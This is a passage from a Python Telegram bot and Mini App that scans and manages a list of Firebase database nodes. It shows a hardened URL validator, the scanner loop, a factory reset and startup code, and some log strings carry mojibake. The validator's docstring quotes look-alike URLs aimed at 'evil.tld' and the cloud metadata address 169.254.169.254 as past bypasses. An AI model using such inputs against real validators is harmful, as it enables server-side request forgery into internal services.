    stamp = datetime.now(timezone.utc).isoformat(timespec="seconds")
    con = sqlite3.connect(db, timeout=8)
    try:
        for target in FORCE_JOIN_REQUIRED:
            con.execute(
                "INSERT OR IGNORE INTO channels(cid, title, added) VALUES(?,?,?)",
                (str(target["id"]), "%s %s" % (target["label"], target["name"]),
                 stamp))
        con.commit()
    finally:
        con.close()


# ==============================================================================
#  FIREBASE PROJECT IDS
#  Strict, host-only validation for anything the manager accepts.  Kept apart
#  from normalize_node() so the original parser stays byte-for-byte as it was.
# ==============================================================================
_FIREBASE_HOST_RE = re.compile(
    r"^(?:[a-z0-9][a-z0-9-]{0,62}\.)+"
    r"(?:firebaseio\.com|firebasedatabase\.app)$", re.I)


def validate_firebase_url(raw: str) -> str:
    """Canonical https root of a Realtime DB project, or '' when invalid.

    Rejects credentials, ports, paths and look-alike hosts -- a substring
    match used to let `https://evil.tld/firebaseio.com` and
    `http://169.254.169.254/firebaseio.com` through.
    """
    text = str(raw or "").strip().strip('",\'').strip()
    if not text:
        return ""
    if "://" not in text:
        text = "https://" + text.lstrip("/")
    try:
        parts = urlsplit(text)
    except Exception:                               # noqa: BLE001
        return ""
    if (parts.scheme or "").lower() not in ("http", "https"):
        return ""
    try:
        has_user = bool(parts.username or parts.password)
        port = parts.port
    except ValueError:                              # junk after the host
        return ""
    if has_user or port:
        return ""
    host = (parts.hostname or "").strip().lower().rstrip(".")
    if not host or not _FIREBASE_HOST_RE.match(host):
        return ""
    path = (parts.path or "").strip("/")
    path = re.sub(r"\.json$", "", path, flags=re.I)
    if path:
        return ""
    if parts.query or parts.fragment:
        return ""
    return "https://" + host


# ==============================================================================
#  INLINE-ONLY UI
#  There is deliberately no reply keyboard: every action is an inline button
#  (and the Mini App opens from an inline web_app button or /app).
# ==============================================================================



# ==============================================================================
#  SCANNER LOOP + ENTRY
# ==============================================================================

def scan_worker():
    while True:
        try:
            _scan_busy.acquire()
            try:
                cache = refresh_cache(force=True)
            finally:
                _scan_busy.release()
            log("scan ok 路 %d devices 路 %d nodes 路 %.1fs" % (
                len(cache["devices"]), cache["node_count"], cache.get("cost", 0)))
        except Exception as exc:
            log("scan failed: %s" % exc)
        time.sleep(SCAN_INTERVAL)


def _load_bot_username():
    global BOT_USERNAME
    try:
        data = _read_json(os.path.join(DATA_DIR, "bot.json"), {})
        BOT_USERNAME = data.get("username") or BOT_USERNAME
    except Exception:
        pass


RESET_FLAG = os.path.join(BASE_DIR, "RESET_DB.flag")
RESET_MARK = os.path.join(DATA_DIR, ".reset_applied")


def factory_reset_if_flagged() -> None:
    """Owner asked for a clean bot: wipe every user/key/channel/config record
    once, keeping the panel directory (nodes.json + health cache) so the app
    still comes up fast.  A token inside the flag stops it from wiping again on
    the next deploy of the same package."""
    try:
        if not os.path.isfile(RESET_FLAG):
            return
        token = (open(RESET_FLAG, encoding="utf-8", errors="ignore").read() or "").strip()
        done = ""
        try:
            done = (open(RESET_MARK, encoding="utf-8", errors="ignore").read() or "").strip()
        except Exception:                           # noqa: BLE001
            done = ""
        if token and token == done:
            return
        keep = {"nodes.json", "node_health.json", "fleet_state.json",
                "fleet_catalog.json", ".reset_applied"}
        removed = []
        for name in os.listdir(DATA_DIR):
            if name in keep:
                continue
            path = os.path.join(DATA_DIR, name)
            try:
                if os.path.isdir(path):
                    import shutil
                    shutil.rmtree(path, ignore_errors=True)
                else:
                    os.remove(path)
                removed.append(name)
            except Exception as exc:                # noqa: BLE001
                log("reset: could not remove %s (%s)" % (name, str(exc)[:60]))
        try:
            with open(RESET_MARK, "w", encoding="utf-8") as fh:
                fh.write(token or "done")
        except Exception:                           # noqa: BLE001
            pass
        log("factory reset: cleared %d data files (%s)" % (
            len(removed), ", ".join(sorted(removed))[:160] or "-"))
    except Exception as exc:                        # noqa: BLE001
        log("factory reset skipped: %s" % str(exc)[:120])


def seed_builtin_nodes() -> None:
    """First run after an upgrade: merge the shipped panel directory in."""
    marker = os.path.join(DATA_DIR, "seed_builtin_v2")
    if os.path.exists(marker):
        return
    try:
        nodes = load_nodes()
        have = set(nodes)
        fresh = [u for u in _builtin_seed() if u not in have]
        room = max(0, MAX_NODES - len(nodes))
        if fresh and room:
            nodes.extend(fresh[:room])
            save_nodes(nodes)
        try:
            with open(marker, "w") as fh:
                fh.write(str(len(nodes)))
        except Exception:                           # noqa: BLE001
            pass
        log("panel seed: +%d 路 total %d" % (len(fresh[:room]), len(nodes)))
    except Exception as exc:                        # noqa: BLE001
        log("panel seed skipped: %s" % str(exc)[:120])


def main(argv=None):
    argv = list(argv or sys.argv[1:])
    _load_bot_username()
    if "--nodes" in argv:
        path = argv[argv.index("--nodes") + 1]
        raw = open(path, encoding="utf-8", errors="ignore").read()
        found = extract_nodes(raw)
        added, total = add_nodes(found)
        mirror_publish_nodes(force=True, wait=True)
        print("found %d 路 new %d 路 total %d" % (len(found), added, total))
        return 0

    web_only = "--web" in argv
    bot_only = "--bot" in argv

    if not os.path.exists(INDEX_FILE):
        log("WARNING: index.html not found next to app.py")

    factory_reset_if_flagged()
    seed_builtin_nodes()
    threading.Thread(target=scan_worker, name="scanner", daemon=True).start()
    try:
        fleet_init().start()
    except Exception as exc:                        # noqa: BLE001
        log("fleet disabled: %s" % str(exc)[:160])
    threading.Thread(target=mirror_backfill, name="mirror", daemon=True).start()
    threading.Thread(target=node_mirror_worker, name="node-mirror", daemon=True).start()
    threading.Thread(target=backup_worker, name="backup", daemon=True).start()
    log("mini app: %s (build v%s)" % (MINIAPP_URL, APP_VERSION))
    log("%s v%s 路 nodes %d 路 owners %s 路 backup every %sh" % (
        BRAND, APP_VERSION, len(load_nodes()), OWNER_IDS, backup_hours()))

    if web_only:
        run_web()
        return 0

    bot = Bot()
    if bot_only:
        asyncio.run(bot.run())
        return 0

    threading.Thread(target=run_web, name="web", daemon=True).start()
    time.sleep(1)
    asyncio.run(bot.run())
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\nstopped")
